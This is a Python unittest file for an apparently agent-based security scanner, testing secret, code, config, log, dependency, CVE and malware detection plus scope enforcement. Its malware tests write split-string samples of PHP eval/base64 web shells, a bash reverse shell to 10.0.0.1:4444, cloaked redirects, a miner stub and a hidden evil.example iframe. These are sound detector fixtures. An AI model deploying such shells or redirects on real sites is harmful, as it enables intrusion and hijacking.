"""Run:  python -m unittest discover -s tests -v   (no network or API key needed)"""

import os
import sys
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
DEMO = os.path.join(ROOT, "examples", "vulnerable-demo")

from secpilot import tools as T  # noqa: E402
from secpilot.scope import ScopeError, _matches  # noqa: E402
from secpilot.tools import cve as cve_mod  # noqa: E402
from secpilot.tools import deps as deps_mod  # noqa: E402
from secpilot.tools import network as net_mod  # noqa: E402


def rules(result):
    return {f.get("rule", "").split(" ")[0] for f in result["findings"]}


class OfflineTools(unittest.TestCase):
    def test_secrets(self):
        r = T.scan_secrets(DEMO)
        self.assertIn("aws-access-key", rules(r))
        self.assertIn("db-url-creds", rules(r))
        self.assertIn("secrets-gitignore", rules(r))
        for f in r["findings"]:  # values must be masked
            self.assertNotIn("hunter2pass", f["detail"])
            self.assertNotIn("AKIAIOSFODNN7EXAMPLE", f["detail"])

    def test_code(self):
        r = T.scan_code(DEMO, use_external=False)
        got = rules(r)
        for rid in ("py-sql-format", "py-shell-true", "py-pickle", "py-flask-ssti", "py-verify-false",
                    "py-yaml-load", "js-sql-template", "js-child-exec", "js-xss-html", "js-open-redirect"):
            self.assertIn(rid, got)

    def test_config(self):
        got = rules(T.audit_config(DEMO))
        for rid in ("docker-root", "docker-secret", "compose-privileged", "compose-docker-sock", "k8s-privileged",
                    "k8s-host-ns", "tf-open-cidr", "tf-s3-public", "tf-rds-public", "ssh-permitrootlogin",
                    "gha-prt", "gha-injection"):
            self.assertIn(rid, got)

    def test_logs(self):
        r = T.analyze_logs(os.path.join(DEMO, "logs"))
        got = rules(r)
        self.assertIn("ssh-success-after-bruteforce", got)
        self.assertIn("ssh-bruteforce", got)
        self.assertIn("web-attack", got)
        self.assertTrue(any("Log4Shell" in f["title"] for f in r["findings"]))

    def test_host_runs(self):
        r = T.audit_local_host()
        self.assertEqual(r["tool"], "audit_local_host")


class Scope(unittest.TestCase):
    def test_matching(self):
        self.assertTrue(_matches("www.example.com", "example.com"))
        self.assertTrue(_matches("example.com", "*.example.com"))
        self.assertFalse(_matches("evilexample.com", "example.com"))
        self.assertTrue(_matches("10.0.0.5", "10.0.0.0/24"))
        self.assertFalse(_matches("10.0.1.5", "10.0.0.0/24"))

    def test_out_of_scope_blocked(self):
        with self.assertRaises(ScopeError):
            T.check_ports("not-authorized.example.org")
        with self.assertRaises(ScopeError):
            T.check_website("https://not-authorized.example.org")


class MalwareScanner(unittest.TestCase):
    """Fake samples are assembled from split strings so this file holds no real signatures."""

    @classmethod
    def setUpClass(cls):
        import tempfile
        cls.tmp = tempfile.TemporaryDirectory()
        d = cls.tmp.name
        J = "".join

        def w(rel_path, data):
            p = os.path.join(d, *rel_path.split("/"))
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "wb") as fh:
                fh.write(data if isinstance(data, bytes) else data.encode())

        w("site/shell.php", J(["<?php ", "ev", "al(base64_", "decode($x)); ?>"]))
        w("site/tiny.php", J(["<?php $_PO", "ST['a']($_PO", "ST['b']); ?>"]))
        w("site/uploads/2026/12/cache.php", "<?php echo 'not an image'; ?>")
        w("site/uploads/index.php", "<?php // Silence is golden.")
        w("site/uploads/2026/12/photo.jpg", b"\xff\xd8\xff\xe0" + b"<?php echo 1; ?>")  # harmless, AV-safe
        w("site/uploads/2026/12/real.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 200)
        w("site/img/logo.png.php", "<?php ?>")
        w("site/.htaccess", J(["RewriteEngine On\nRewriteCond %{HTTP_USER_AGENT} (android|iphone) [NC]\n",
                               "RewriteRule ^(.*)$ https://spam.example/ [R=302,L]\n",
                               "AddType application/x-httpd-p", "hp .jpg\n"]))
        w("site/js/inject.js", J(["if (document.referrer.indexOf('google') > -1) { window.loca",
                                  "tion.href = 'https://spam.example/'; }"]))
        w("site/js/app-store.js", J(["if (/Android/.test(navigator.userAgent)) { window.loca",
                                     "tion.href = 'https://play.google.com/store/apps/x'; }"]))
        w("site/js/miner.js", J(["var m = new Coin", "Hive.Anonymous('k');"]))
        w("site/footer.html", '<iframe src="https://www.googletagmanager.com/ns.html?id=GTM-X" height="0" width="0" '
                              'style="display:none;visibility:hidden"></iframe>\n'
                              '<iframe src="https://evil.example/x" width="0" height="0"></iframe>')
        w("site/gtm-only.html", '<iframe src="https://www.googletagmanager.com/ns.html?id=GTM-X" height="0" width="0" '
                                'style="display:none;visibility:hidden"></iframe>')
        w("site/db-backup.sql", "-- dump")
        w("site/sitemap.xml.gz", b"\x1f\x8b")
        w("site/tool.exe", b"MZ" + b"\x00" * 58 + (64).to_bytes(4, "little") + b"PE\x00\x00" + b"\x00" * 100)
        w("site/run.sh", J(["bash -i >& /dev/", "tcp/10.0.0.1/4444 0>&1"]))
        w("site/clean.php", "<?php echo htmlspecialchars($_GET['q'] ?? '', ENT_QUOTES); ?>")
        # Real-world false alarms seen on a WordPress site - none of these may be reported:
        w("site/wp/comment.php", J(["<?php\n// Does not include \"http://\" or \"https://\".\n",
                                    "$sql = \"SELECT `ID` FROM `wp_posts` WHERE x = '\" . $_GET['x'] . \"' AND `y`\";\n",
                                    "if ( empty( array_filter( $_POST['id'] ) ) ) {}\n",
                                    "$icon = includes_url( 'images/rss.png' );\n",
                                    "private static function ExecuteRequest( $pUrl ) {}\n"]))
        w("site/wp/form.html", '<iframe src="https://docs.google.com/forms/d/e/x/viewform?embedded=true" width="640" '
                               'height="1501" frameborder="0" marginheight="0" marginwidth="0">Loading...</iframe>')
        w("site/wp/crypto.php", "<?php $t = \"" + "\\x8f\\x01\\xc3\\xfe" * 10 + "\";")
        w("site/wp/inject.php", J(["<?php\n/*7a9b*/ @include \"", "\\x2f\\x68\\x6f\\x6d\\x65", "/x.ico\"; /*7a9b*/\n"]))
        w("site/wflogs/rules.php", J(["<?php $sig = 'Files", "Man'; ?>"]))
        w("site/lib/vendor/src/Cache/Item.php", "<?php class Item {}")
        w("site/wp/Text/Diff/Engine/shell.php", "<?php class Text_Diff_Engine_shell {}")
        w("site/tmp/x.php", "<?php echo 'dropped'; ?>")
        import zipfile
        with zipfile.ZipFile(os.path.join(d, "site", "theme.zip"), "w") as z:
            z.writestr("theme/functions.php", J(["<?php @ev", "al(gzin", "flate($p)); ?>"]))
        cls.r = T.scan_malware(os.path.join(d, "site"), recent_days=1)
        cls.by_rule = {}
        for f in cls.r["findings"]:
            cls.by_rule.setdefault(f["rule"], []).append(f["location"])

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def hit(self, rule, where):
        self.assertTrue(any(where in loc for loc in self.by_rule.get(rule, [])), f"{rule} not reported for {where}: {self.by_rule}")

    def test_detections(self):
        self.hit("php-eval-decode", "shell.php")
        self.hit("php-var-function", "tiny.php")
        self.hit("script-in-uploads", "uploads/2026/12/cache.php")
        self.hit("code-in-image", "photo.jpg")
        self.hit("double-ext", "logo.png.php")
        self.hit("conf-cloaked-redirect", ".htaccess")
        self.hit("conf-code-in-images", ".htaccess")
        self.hit("js-device-redirect", "inject.js")
        self.hit("crypto-miner", "miner.js")
        self.hit("hidden-iframe", "footer.html")
        self.hit("backup-file", "db-backup.sql")
        self.hit("executable", "tool.exe")
        self.hit("reverse-shell", "run.sh")
        self.hit("php-eval-decode", "theme.zip!/theme/functions.php")
        self.hit("recent-files", "")
        self.hit("php-hidden-include", "wp/inject.php")  # inline /*x*/ comment must not hide the code after it
        self.hit("script-in-uploads", "tmp/x.php")

    def test_security_tool_signatures_are_info_only(self):
        f = [x for x in self.r["findings"] if "wflogs/rules.php" in x["location"]]
        self.assertTrue(f)
        self.assertTrue(all(x["severity"] == "info" for x in f))

    def test_no_false_alarms(self):
        flagged = " ".join(loc for locs in self.by_rule.values() for loc in locs if "recent" not in loc)
        for clean in ("uploads/index.php", "real.jpg", "sitemap.xml.gz", "clean.php", "app-store.js", "gtm-only.html",
                      "wp/comment.php", "wp/form.html", "wp/crypto.php", "Cache/Item.php", "Engine/shell.php"):
            self.assertNotIn(clean, flagged)
        self.assertTrue(any(loc.endswith("footer.html:2") for loc in self.by_rule["hidden-iframe"]))  # evil one, not GTM

    def test_antivirus_blocked_file_is_reported(self):
        from secpilot.tools import malware as mal
        p = os.path.join(self.tmp.name, "site", "clean.php")
        err = OSError(22, "Invalid argument")
        with mock.patch("builtins.open", side_effect=err), mock.patch.object(mal.os, "name", "nt"):
            fs, kind, _ = mal._scan_one(p, os.path.join(self.tmp.name, "site"), 0)
        self.assertEqual(kind, "av-blocked")
        self.assertEqual(fs[0].rule, "av-blocked")

    def test_scanner_does_not_flag_itself(self):
        r = T.scan_malware(os.path.join(ROOT, "secpilot"))
        self.assertEqual([f for f in r["findings"] if f["severity"] in ("critical", "high")], [])


class PublicWebsiteCheck(unittest.TestCase):
    """check_website_public: any site, no scope, but browser-level only (never probes paths or legacy TLS)."""

    def _run(self, status, headers):
        from secpilot.tools import web as web_mod
        calls = []

        def fake_get(url, follow=True, timeout=15):
            calls.append(url)
            if url.startswith("http://"):
                return 301, {"location": "https://not-authorized.example.org/"}, "", url
            return status, headers, "<html></html>", url

        with mock.patch.object(web_mod, "_get", side_effect=fake_get), \
             mock.patch.object(web_mod, "_tls", return_value=([], {"protocol": "TLSv1.3"})) as tls:
            r = T.check_website_public("not-authorized.example.org")
        return r, calls, tls

    def test_no_scope_needed_and_no_probing(self):
        r, calls, tls = self._run(200, {"set-cookie": ""})
        self.assertEqual(r["tool"], "check_website_public")
        self.assertIn("hdr-strict-transport-security", rules(r))
        self.assertEqual(len(calls), 2)  # one page load + one http->https redirect check, nothing else
        self.assertFalse(any(p in u for u in calls for p in ("/.git", "/.env", "phpinfo", "server-status")))
        self.assertFalse(tls.call_args.kwargs.get("legacy", True))  # no legacy-TLS handshakes

    def test_blocked_site_not_reported_clean(self):
        r, _, _ = self._run(403, {})
        self.assertEqual(rules(r), {"blocked"})


class MockedInternet(unittest.TestCase):
    def test_deps_osv(self):
        # Answer by package name, not position: file walk order differs between Windows and Linux.
        def batch(url, body, **k):
            return {"results": [{"vulns": [{"id": "GHSA-562c-5r94-xh97"}]} if q["package"]["name"] == "flask" else {}
                                for q in body["queries"]]}
        vuln = {"id": "GHSA-562c-5r94-xh97", "summary": "Flask session cookie disclosure",
                "aliases": ["CVE-2023-30861"], "database_specific": {"severity": "HIGH"},
                "affected": [{"package": {"name": "Flask", "ecosystem": "PyPI"},
                              "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.2.5"}]},
                                         {"type": "ECOSYSTEM", "events": [{"introduced": "2.3.0"}, {"fixed": "2.3.2"}]}]}]}
        with mock.patch.object(deps_mod, "post_json", side_effect=batch), \
             mock.patch.object(deps_mod, "get_json", return_value=vuln) as gj:
            r = T.audit_dependencies(DEMO)
        vf = [f for f in r["findings"] if "GHSA" in f["rule"]]
        self.assertEqual(len(vf), 1)
        self.assertTrue(vf[0]["title"].startswith("flask@0.12.2"))
        self.assertEqual(vf[0]["severity"], "high")
        self.assertIn("Upgrade flask to 2.2.5 or later", vf[0]["fix"])  # same line as 0.12.2, not 2.3.2
        self.assertIn("2.3.2", vf[0]["fix"])                            # other line still mentioned
        self.assertIn("CVE-2023-30861", vf[0]["rule"])
        self.assertIn("unpinned", rules(r))
        self.assertEqual(gj.call_count, 1)
        self.assertEqual(r["upgrade_plan"], ["flask (PyPI) 0.12.2 -> 2.2.5 fixes 1 of 1 advisories"])

    def test_deps_lookup_failure_not_called_no_fix(self):
        def batch(url, body, **k):
            return {"results": [{"vulns": [{"id": "GHSA-x"}]} if q["package"]["name"] == "flask" else {}
                                for q in body["queries"]]}
        with mock.patch.object(deps_mod, "post_json", side_effect=batch), \
             mock.patch.object(deps_mod, "get_json", side_effect=TimeoutError("slow")) as gj, \
             mock.patch.object(deps_mod.time, "sleep"):
            r = T.audit_dependencies(DEMO)
        self.assertEqual(gj.call_count, 2)  # retried once
        self.assertIn("couldn't be looked up", r["upgrade_plan"][0])
        self.assertNotIn("list no fixed version", r["upgrade_plan"][0])

    def test_deps_version_order(self):
        k = deps_mod._vkey
        self.assertGreater(k("10.0"), k("9.1"))
        self.assertGreater(k("2.10.0"), k("2.9.9"))
        self.assertEqual(k("1.2"), k("1.2.0"))
        self.assertLess(k("2.0.0rc1"), k("2.0.0"))
        self.assertLess(k("2.0.0-beta.1"), k("2.0.0"))
        self.assertEqual(k("v1.4.0"), k("1.4.0"))
        best = deps_mod._best_fix
        self.assertEqual(best(["1.2.5", "2.0.3", "10.0.1"], "2.0.1"), "2.0.3")
        self.assertEqual(best(["9.1", "10.0"], "9.5"), "10.0")
        self.assertEqual(best(["1.0", "2.0"], "3.0"), "2.0")  # nothing above: newest fix
        self.assertIsNone(best([], "1.0"))

    def test_deps_name_matching(self):
        adv = {"affected": [{"package": {"name": "python-dateutil", "ecosystem": "PyPI"},
                             "ranges": [{"type": "ECOSYSTEM", "events": [{"fixed": "2.8.1"}]},
                                        {"type": "GIT", "events": [{"fixed": "abc123def"}]}]},
                            {"package": {"name": "python-dateutil", "ecosystem": "npm"},
                             "ranges": [{"type": "SEMVER", "events": [{"fixed": "9.9.9"}]}]}]}
        self.assertEqual(deps_mod._fixed(adv, "Python_DateUtil", "PyPI"), ["2.8.1"])  # no git hash, no npm entry
        self.assertEqual(deps_mod._fixed(adv, "python_dateutil", "npm"), [])         # npm names are exact

    def test_cve(self):
        nvd = {"vulnerabilities": [{"cve": {"id": "CVE-2024-6387", "published": "2024-07-01T13:15:00",
               "descriptions": [{"lang": "en", "value": "regreSSHion race condition in OpenSSH sshd"}],
               "metrics": {"cvssMetricV31": [{"cvssData": {"version": "3.1", "baseScore": 8.1, "baseSeverity": "HIGH",
                                                            "vectorString": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H"}}]},
               "weaknesses": [{"description": [{"value": "CWE-364"}]}], "references": [{"url": "https://x"}]}}]}
        epss = {"data": [{"epss": "0.9", "percentile": "0.99"}]}
        kev = {"vulnerabilities": [{"cveID": "CVE-2024-6387", "dateAdded": "2024-07-02", "requiredAction": "patch",
                                    "knownRansomwareCampaignUse": "Unknown"}]}
        with mock.patch.object(cve_mod, "get_json", side_effect=lambda u, **k: epss if "epss" in u else nvd), \
             mock.patch.object(cve_mod, "cached_json", return_value=kev):
            r = T.lookup_vulnerability("cve-2024-6387")["result"]
        self.assertEqual(r["cvss"]["score"], 8.1)
        self.assertTrue(r["cisa_kev"]["actively_exploited"])
        self.assertEqual(r["epss"]["probability_30d"], 0.9)

    def test_dns_email(self):
        def fake(name, rtype):
            if rtype == "MX":
                return {"AD": False, "Answer": [{"type": 15, "data": "10 mx.example.com."}]}
            if rtype == "TXT" and name == "example.com":
                return {"Answer": [{"type": 16, "data": '"v=spf1 include:_spf.google.com +all"'}]}
            if rtype == "TXT" and name.startswith("_dmarc"):
                return {"Answer": [{"type": 16, "data": '"v=DMARC1; p=none"'}]}
            return {}
        with mock.patch.object(net_mod, "_doh", side_effect=fake):
            got = rules(T.check_dns_email("example.com"))
        for rid in ("spf-plusall", "dmarc-none", "dmarc-rua", "dkim", "caa", "dnssec"):
            self.assertIn(rid, got)


class AgentWiring(unittest.TestCase):
    def test_validate_input(self):
        t = T.BY_NAME["check_ports"]
        self.assertIsNone(T.validate_input(t, {"host": "x", "ports": [22]}))
        self.assertIsNotNone(T.validate_input(t, {}))
        self.assertIsNotNone(T.validate_input(t, {"host": 5}))
        self.assertIsNotNone(T.validate_input(t, {"host": "x", "bogus": 1}))

    def test_mcp_tools_match_registry(self):
        import asyncio
        from secpilot.mcp_server import server
        names = {t.name for t in asyncio.run(server.list_tools())}
        self.assertEqual(names, set(T.BY_NAME))


if __name__ == "__main__":
    unittest.main()
